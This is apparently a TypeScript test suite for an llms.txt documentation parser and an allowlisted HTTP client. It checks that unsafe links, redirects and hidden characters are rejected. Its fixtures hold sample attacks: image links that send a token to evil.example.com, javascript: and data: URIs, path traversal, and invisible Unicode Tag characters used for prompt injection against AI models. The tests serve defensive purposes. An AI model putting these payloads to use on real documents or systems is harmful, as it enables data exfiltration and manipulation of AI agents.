import type dns from "node:dns";
import { EventEmitter } from "node:events";
import type http from "node:http";
import { PassThrough } from "node:stream";
import { describe, expect, it } from "vitest";
import {
  ContractSpecError,
} from "../src/adapters/contract-spec.js";
import {
  DEFAULT_ALLOWED_HOSTS,
  HardenedHttpClient,
  HttpClientError,
  type DnsLookupAllFn,
  type HttpTransportFn,
} from "../src/adapters/http-client.js";
import {
  DocsLlmsTxtAdapter,
  LlmsTxtParseError,
  parseLlmsTxt,
} from "../src/adapters/llms-txt.js";
import { createDefaultAdapterRegistry } from "../src/adapters/registry.js";

class MockIncomingMessage extends PassThrough {
  public statusCode: number;
  public headers: http.IncomingHttpHeaders;

  public constructor(statusCode: number, headers: http.IncomingHttpHeaders) {
    super();
    this.statusCode = statusCode;
    this.headers = headers;
  }
}

class MockClientRequest extends EventEmitter {
  public destroy(err?: Error): this {
    if (err !== undefined) {
      this.emit("error", err);
    }
    return this;
  }

  public end(): this {
    return this;
  }
}

interface RecordedRequest {
  readonly method: string;
  readonly hostname: string;
  readonly path: string;
}

interface MockRouteResponse {
  readonly statusCode: number;
  readonly body: string;
  readonly headers?: http.IncomingHttpHeaders;
}

function createStubDns(): DnsLookupAllFn {
  const publicRecords: Record<string, dns.LookupAddress[]> = {
    "developers.cloudflare.com": [{ address: "104.18.1.1", family: 4 }],
    "modelcontextprotocol.io": [{ address: "104.18.2.2", family: 4 }],
    "zod.dev": [{ address: "104.18.3.3", family: 4 }],
    "llmstxt.org": [{ address: "104.18.4.4", family: 4 }],
    "docs.blender.org": [{ address: "104.18.5.5", family: 4 }],
    "xn--bcher-kva.example.com": [{ address: "104.18.6.6", family: 4 }],
  };
  return (hostname, _options, callback) => {
    const found = publicRecords[hostname];
    if (found === undefined) {
      const err: NodeJS.ErrnoException = new Error(`ENOTFOUND ${hostname}`);
      err.code = "ENOTFOUND";
      callback(err, []);
      return;
    }
    callback(null, found);
  };
}

function createRoutedClient(
  handler: (req: RecordedRequest) => MockRouteResponse,
  extraAllowedHosts: readonly string[] = [],
): { client: HardenedHttpClient; requests: RecordedRequest[] } {
  const requests: RecordedRequest[] = [];

  const transport: HttpTransportFn = (options, callback) => {
    const req = new MockClientRequest();
    queueMicrotask(() => {
      const recorded: RecordedRequest = {
        method: String(options.method ?? "GET"),
        hostname: String(options.hostname ?? ""),
        path: String(options.path ?? ""),
      };
      requests.push(recorded);

      const routeResult = handler(recorded);
      const res = new MockIncomingMessage(
        routeResult.statusCode,
        routeResult.headers ?? { "content-type": "text/markdown; charset=utf-8" },
      );
      callback(res as unknown as http.IncomingMessage);
      res.end(routeResult.body);
    });
    return req as unknown as http.ClientRequest;
  };

  const client = new HardenedHttpClient({
    allowedHosts: [...DEFAULT_ALLOWED_HOSTS, ...extraAllowedHosts],
    maxRetries: 0,
    transport,
    dnsLookup: createStubDns(),
  });

  return { client, requests };
}

describe("parseLlmsTxt", () => {
  it("handles BOM + CRLF, H1, multi-line blockquote summary, same-origin Base URL, and Optional section", () => {
    const raw =
      "\uFEFF# Cloudflare Docs\r\n" +
      "> Build serverless applications\r\n" +
      "> on the global network.\r\n" +
      "Base URL: https://developers.cloudflare.com/workers/\r\n\r\n" +
      "## Getting Started\r\n" +
      "- [Quickstart](get-started/guide.md): Start building Workers\r\n" +
      "* [External Spec](https://modelcontextprotocol.io/llms.txt)\r\n\r\n" +
      "## Optional\r\n" +
      "- [Changelog](/changelog.md): Release notes\r\n";

    const parsed = parseLlmsTxt(raw, "https://developers.cloudflare.com/llms.txt");
    expect(parsed.title).toBe("Cloudflare Docs");
    expect(parsed.summary).toBe("Build serverless applications on the global network.");
    expect(parsed.baseUrl).toBe("https://developers.cloudflare.com/workers/");
    expect(parsed.truncated).toBe(false);
    expect(parsed.linkCount).toBe(3);
    expect(parsed.sections).toHaveLength(2);

    const gettingStarted = parsed.sections[0];
    expect(gettingStarted?.isOptional).toBe(false);
    expect(gettingStarted?.links[0]).toEqual({
      title: "Quickstart",
      url: "https://developers.cloudflare.com/workers/get-started/guide.md",
      description: "Start building Workers",
      sameOrigin: true,
    });
    expect(gettingStarted?.links[1]).toEqual({
      title: "External Spec",
      url: "https://modelcontextprotocol.io/llms.txt",
      sameOrigin: false,
    });

    const optionalSection = parsed.sections[1];
    expect(optionalSection?.isOptional).toBe(true);
    expect(optionalSection?.links[0]?.url).toBe("https://developers.cloudflare.com/changelog.md");
  });

  it("ignores markdown images, drops non-https links, and rejects cross-origin Base URL overrides", () => {
    const raw = [
      "# Security Test",
      "Base URL: https://evil.example.com/phish/",
      "",
      "## Links",
      "![exfil](https://evil.example.com/leak?token=secret)",
      "- ![nested-exfil](https://evil.example.com/leak2)",
      "- [XSS](javascript:alert(1)): Bad scheme",
      "- [Insecure](http://developers.cloudflare.com/docs): HTTP only",
      "- [Data](data:text/plain,hi): Data URI",
      "- [Valid](guide/intro.md): Safe relative link",
    ].join("\n");

    const parsed = parseLlmsTxt(raw, "https://developers.cloudflare.com/workers/llms.txt");
    expect(parsed.baseUrl).toBeUndefined();
    expect(parsed.linkCount).toBe(1);
    expect(parsed.sections[0]?.links).toEqual([
      {
        title: "Valid",
        url: "https://developers.cloudflare.com/workers/guide/intro.md",
        description: "Safe relative link",
        sameOrigin: true,
      },
    ]);
  });

  it("caps total links at 100 and sets truncated to true", () => {
    const lines = ["# Big Index", "", "## All Links"];
    for (let i = 0; i < 120; i += 1) {
      lines.push(`- [Doc ${i}](https://developers.cloudflare.com/doc-${i}): Item ${i}`);
    }

    const parsed = parseLlmsTxt(lines.join("\n"), "https://developers.cloudflare.com/llms.txt");
    expect(parsed.linkCount).toBe(100);
    expect(parsed.truncated).toBe(true);
  });

  it("throws LlmsTxtParseError when required H1 heading is missing", () => {
    expect(() => parseLlmsTxt("## Only H2\n- [A](https://zod.dev/a)", "https://zod.dev/llms.txt")).toThrow(
      LlmsTxtParseError,
    );
  });

  it("strips invisible zero-width, bidi override, and Unicode Tags characters (OWASP LLM01:2026)", () => {
    const hiddenTags = "\u{E0049}\u{E0067}\u{E006E}\u{E006F}\u{E0072}\u{E0065}";
    const raw = [
      `# Safe\u200BTitle\uFEFF${hiddenTags}`,
      `> Summary\u202E text\u2060 here${hiddenTags}`,
      "",
      "## Section",
      `- [Link\u200CName${hiddenTags}](https://zod.dev/docs): Desc\u200Dription\u202E${hiddenTags}`,
    ].join("\n");

    const parsed = parseLlmsTxt(raw, "https://zod.dev/llms.txt");
    expect(parsed.title).toBe("SafeTitle");
    expect(parsed.summary).toBe("Summary text here");
    expect(parsed.sections[0]?.links[0]).toEqual({
      title: "LinkName",
      url: "https://zod.dev/docs",
      description: "Description",
      sameOrigin: true,
    });
  });

  it("extracts pre-H2 links, ### H3 subsections, and indented bullets while still blocking images and unsafe schemes", () => {
    const raw = [
      "# Model Context Protocol",
      "",
      "- [What is MCP?](https://modelcontextprotocol.io/docs/intro.md)",
      "  - [Indented Client](https://modelcontextprotocol.io/docs/client.md): Client guide",
      "- ![exfil](https://evil.example.com/p.png)",
      "- [Bad JS](javascript:alert(1))",
      "- [Insecure HTTP](http://modelcontextprotocol.io/docs/http.md)",
      "",
      "### Tools",
      "- [MCP Inspector](https://modelcontextprotocol.io/docs/inspector.md): Debug servers",
      "  * ![exfil2](https://evil.example.com/p2.png)",
    ].join("\n");

    const parsed = parseLlmsTxt(raw, "https://modelcontextprotocol.io/llms.txt");
    expect(parsed.title).toBe("Model Context Protocol");
    expect(parsed.linkCount).toBe(3);
    expect(parsed.sections).toHaveLength(2);
    expect(parsed.sections[0]?.name).toBe("Documentation");
    expect(parsed.sections[0]?.links.map((l) => l.title)).toEqual([
      "What is MCP?",
      "Indented Client",
    ]);
    expect(parsed.sections[1]?.name).toBe("Tools");
    expect(parsed.sections[1]?.links.map((l) => l.title)).toEqual(["MCP Inspector"]);
  });

  it("supports balanced parentheses and <url>, rejects // protocol-relative URLs, and handles 200 KiB malformed lines in linear time (P2-08)", () => {
    const raw = [
      "# Docs Index",
      "",
      "## Links",
      "- [Wiki](https://en.wikipedia.org/wiki/Foo_(bar)): Balanced parens",
      "- [Doc](<https://zod.dev/docs>): Angle bracketed",
      "- [Phish](//evil.com/phish): Protocol-relative must be rejected",
    ].join("\n");

    const parsed = parseLlmsTxt(raw, "https://zod.dev/llms.txt");
    expect(parsed.linkCount).toBe(2);
    expect(parsed.sections[0]?.links).toEqual([
      {
        title: "Wiki",
        url: "https://en.wikipedia.org/wiki/Foo_(bar)",
        description: "Balanced parens",
        sameOrigin: false,
      },
      {
        title: "Doc",
        url: "https://zod.dev/docs",
        description: "Angle bracketed",
        sameOrigin: true,
      },
    ]);

    const hugeMalformedLine = `- [Long](https://zod.dev/${"a".repeat(200 * 1024)}`;
    const startMs = performance.now();
    const hugeParsed = parseLlmsTxt(`# Perf\n## S\n${hugeMalformedLine}`, "https://zod.dev/llms.txt");
    const elapsedMs = performance.now() - startMs;

    expect(hugeParsed.linkCount).toBe(0);
    expect(elapsedMs).toBeLessThan(250);
  });
});

describe("HardenedHttpClient.getText", () => {
  it("accepts text/plain; charset=utf-8 and text/markdown", async () => {
    const { client } = createRoutedClient((req) => {
      if (req.path === "/plain") {
        return {
          statusCode: 200,
          headers: { "content-type": "text/plain; charset=utf-8" },
          body: "# Plain\n",
        };
      }
      return {
        statusCode: 200,
        headers: { "content-type": "text/markdown" },
        body: "# Markdown\n",
      };
    });

    await expect(client.getText("https://zod.dev/plain")).resolves.toBe("# Plain\n");
    await expect(client.getText("https://zod.dev/md")).resolves.toBe("# Markdown\n");
  });

  it("rejects text/html Content-Type and HTML-disguised-as-text bodies", async () => {
    const { client } = createRoutedClient((req) => {
      if (req.path === "/html") {
        return {
          statusCode: 200,
          headers: { "content-type": "text/html; charset=utf-8" },
          body: "<html><body>Not llms.txt</body></html>",
        };
      }
      return {
        statusCode: 200,
        headers: { "content-type": "text/plain; charset=utf-8" },
        body: "\uFEFF  <!DOCTYPE html><html><body>SPA fallback</body></html>",
      };
    });

    await expect(client.getText("https://zod.dev/html")).rejects.toMatchObject({
      name: "HttpClientError",
      code: "INVALID_CONTENT_TYPE",
    });
    await expect(client.getText("https://zod.dev/spa")).rejects.toMatchObject({
      name: "HttpClientError",
      code: "INVALID_CONTENT_TYPE",
    });
  });

  it("enforces the 512 KiB decoded text cap", async () => {
    const oversized = `# Big\n${"A".repeat(520 * 1024)}`;
    const { client } = createRoutedClient(() => ({
      statusCode: 200,
      headers: { "content-type": "text/plain" },
      body: oversized,
    }));

    await expect(client.getText("https://zod.dev/llms.txt")).rejects.toBeInstanceOf(HttpClientError);
    await expect(client.getText("https://zod.dev/llms.txt")).rejects.toMatchObject({
      code: "DECODED_SIZE_EXCEEDED",
    });
  });
});

describe("DocsLlmsTxtAdapter", () => {
  it("resolves curated aliases and explicit allowlisted /llms.txt URLs, with optional topic filter", async () => {
    const { client, requests } = createRoutedClient((req) => {
      if (req.hostname === "developers.cloudflare.com" && req.path === "/llms.txt") {
        return {
          statusCode: 200,
          body: "# Cloudflare\n## Products\n- [Workers](https://developers.cloudflare.com/workers/): Serverless\n- [R2](https://developers.cloudflare.com/r2/): Storage\n",
        };
      }
      if (req.hostname === "developers.cloudflare.com" && req.path === "/workers/llms.txt") {
        return {
          statusCode: 200,
          body: "# Workers\n## Guide\n- [Durable Objects](https://developers.cloudflare.com/durable-objects/): State\n",
        };
      }
      if (req.hostname === "modelcontextprotocol.io" && req.path === "/llms.txt") {
        return {
          statusCode: 200,
          body: "# Model Context Protocol\n## Core\n- [Spec](https://modelcontextprotocol.io/specification): MCP spec\n",
        };
      }
      return { statusCode: 404, body: "Not Found" };
    });

    const adapter = new DocsLlmsTxtAdapter(client);

    const cfFinding = await adapter.fetch({ ecosystem: "docs", name: "cloudflare", version: "workers" });
    expect(cfFinding.status).toBe("verified");
    if (cfFinding.status === "verified") {
      expect(cfFinding.data.title).toBe("Cloudflare");
      expect(cfFinding.data.matchedLinks).toHaveLength(1);
      expect(cfFinding.data.matchedLinks?.[0]?.title).toBe("Workers");
    }

    const mcpFinding = await adapter.fetch({ ecosystem: "documentation", name: "mcp" });
    expect(mcpFinding.status).toBe("verified");

    const explicitFinding = await adapter.fetch({
      ecosystem: "llms-txt",
      name: "https://developers.cloudflare.com/workers/llms.txt",
    });
    expect(explicitFinding.status).toBe("verified");
    expect(requests.map((r) => `${r.hostname}${r.path}`)).toEqual([
      "developers.cloudflare.com/llms.txt",
      "modelcontextprotocol.io/llms.txt",
      "developers.cloudflare.com/workers/llms.txt",
    ]);
  });

  it("rejects non-allowlisted hosts as failed and non-llms.txt paths / 404 / HTML as not_applicable", async () => {
    const { client } = createRoutedClient((req) => {
      if (req.path === "/llms.txt" && req.hostname === "zod.dev") {
        return {
          statusCode: 200,
          headers: { "content-type": "text/html" },
          body: "<html>404</html>",
        };
      }
      return { statusCode: 404, body: "Not Found" };
    });

    const adapter = new DocsLlmsTxtAdapter(client);

    const evilHost = await adapter.fetch({
      ecosystem: "docs",
      name: "https://evil.example.com/llms.txt",
    });
    expect(evilHost.status).toBe("failed");
    if (evilHost.status === "failed") {
      expect(evilHost.errorCode).toBe("HOST_NOT_ALLOWED");
    }

    const fullPath = await adapter.fetch({
      ecosystem: "docs",
      name: "https://developers.cloudflare.com/llms-full.txt",
    });
    expect(fullPath.status).toBe("not_applicable");

    const unknownAlias = await adapter.fetch({ ecosystem: "docs", name: "unknown-framework" });
    expect(unknownAlias.status).toBe("not_applicable");

    const htmlFallback = await adapter.fetch({ ecosystem: "docs", name: "zod" });
    expect(htmlFallback.status).toBe("not_applicable");

    const notFound = await adapter.fetch({ ecosystem: "docs", name: "llmstxt" });
    expect(notFound.status).toBe("not_applicable");
  });

  it("rethrows AbortError (F-03) and auto-routes via createDefaultAdapterRegistry", async () => {
    const { client } = createRoutedClient(() => ({
      statusCode: 200,
      body: "# MCP\n## Core\n- [Intro](https://modelcontextprotocol.io/intro)\n",
    }));

    const registry = createDefaultAdapterRegistry(client);
    const results = await registry.runForQuery({ ecosystem: "docs", name: "mcp" });
    expect(results.map((r) => r.adapterId)).toEqual(["docs-llms-txt"]);
    expect(results[0]?.finding.status).toBe("verified");

    const controller = new AbortController();
    controller.abort();
    const adapter = new DocsLlmsTxtAdapter(client);
    await expect(adapter.fetch({ ecosystem: "docs", name: "mcp" }, controller.signal)).rejects.toThrow();
  });

  it("supports extraAllowedHosts for bare custom hosts while rejecting un-allowlisted hosts and invalid custom hosts", async () => {
    const { client } = createRoutedClient(
      (req) => {
        if (req.hostname === "docs.blender.org" && req.path === "/llms.txt") {
          return {
            statusCode: 200,
            body: "# Blender Docs\n## API\n- [bpy](https://docs.blender.org/api/current/): Python API\n",
          };
        }
        return { statusCode: 404, body: "Not Found" };
      },
      ["docs.blender.org"],
    );

    const adapter = new DocsLlmsTxtAdapter(client, {
      extraAllowedHosts: ["docs.blender.org"],
    });

    const customFinding = await adapter.fetch({
      ecosystem: "docs",
      name: "docs.blender.org",
    });
    expect(customFinding.status).toBe("verified");
    if (customFinding.status === "verified") {
      expect(customFinding.data.title).toBe("Blender Docs");
    }

    const unallowlisted = await adapter.fetch({
      ecosystem: "docs",
      name: "https://evil.example.com/llms.txt",
    });
    expect(unallowlisted.status).toBe("failed");
    if (unallowlisted.status === "failed") {
      expect(unallowlisted.errorCode).toBe("HOST_NOT_ALLOWED");
    }

    expect(() => new DocsLlmsTxtAdapter(client, { extraAllowedHosts: ["*.evil.com"] })).toThrow(
      ContractSpecError,
    );
    expect(() => new DocsLlmsTxtAdapter(client, { extraAllowedHosts: ["127.0.0.1"] })).toThrow(
      ContractSpecError,
    );
  });

  it("blocks explicit non-docs DEFAULT_ALLOWED_HOSTS URLs, cross-host redirects to api.github.com, bare-host traversal, and supports IDN bare hosts (S3B-02, S3B-07)", async () => {
    const { client, requests } = createRoutedClient(
      (req) => {
        if (req.hostname === "docs.blender.org" && req.path === "/llms.txt") {
          return {
            statusCode: 302,
            headers: { location: "https://api.github.com/llms.txt" },
            body: "",
          };
        }
        if (req.hostname === "xn--bcher-kva.example.com" && req.path === "/llms.txt") {
          return {
            statusCode: 200,
            body: "# B\u00FCcher Docs\n## Guide\n- [Read](https://xn--bcher-kva.example.com/guide): Guide\n",
          };
        }
        return { statusCode: 404, body: "Not Found" };
      },
      ["docs.blender.org", "xn--bcher-kva.example.com"],
    );

    const adapter = new DocsLlmsTxtAdapter(client, {
      extraAllowedHosts: ["docs.blender.org", "xn--bcher-kva.example.com"],
    });

    for (const nonDocsUrl of [
      "https://api.github.com/llms.txt",
      "https://huggingface.co/llms.txt",
    ]) {
      const blocked = await adapter.fetch({ ecosystem: "docs", name: nonDocsUrl });
      expect(blocked.status).toBe("failed");
      if (blocked.status === "failed") {
        expect(blocked.errorCode).toBe("HOST_NOT_ALLOWED");
      }
    }
    expect(requests).toHaveLength(0);

    const traversal = await adapter.fetch({
      ecosystem: "docs",
      name: "docs.blender.org/../../evil",
    });
    expect(traversal.status).toBe("not_applicable");
    expect(requests).toHaveLength(0);

    const redirectBlocked = await adapter.fetch({
      ecosystem: "docs",
      name: "https://docs.blender.org/llms.txt",
    });
    expect(redirectBlocked.status).toBe("failed");
    if (redirectBlocked.status === "failed") {
      expect(redirectBlocked.errorCode).toBe("REDIRECT_BLOCKED");
    }

    const idnFinding = await adapter.fetch({
      ecosystem: "docs",
      name: "b\u00FCcher.example.com",
    });
    expect(idnFinding.status).toBe("verified");
    if (idnFinding.status === "verified") {
      expect(idnFinding.sourceUrl).toBe("https://xn--bcher-kva.example.com/llms.txt");
      expect(idnFinding.data.title).toBe("B\u00FCcher Docs");
    }
  });
});
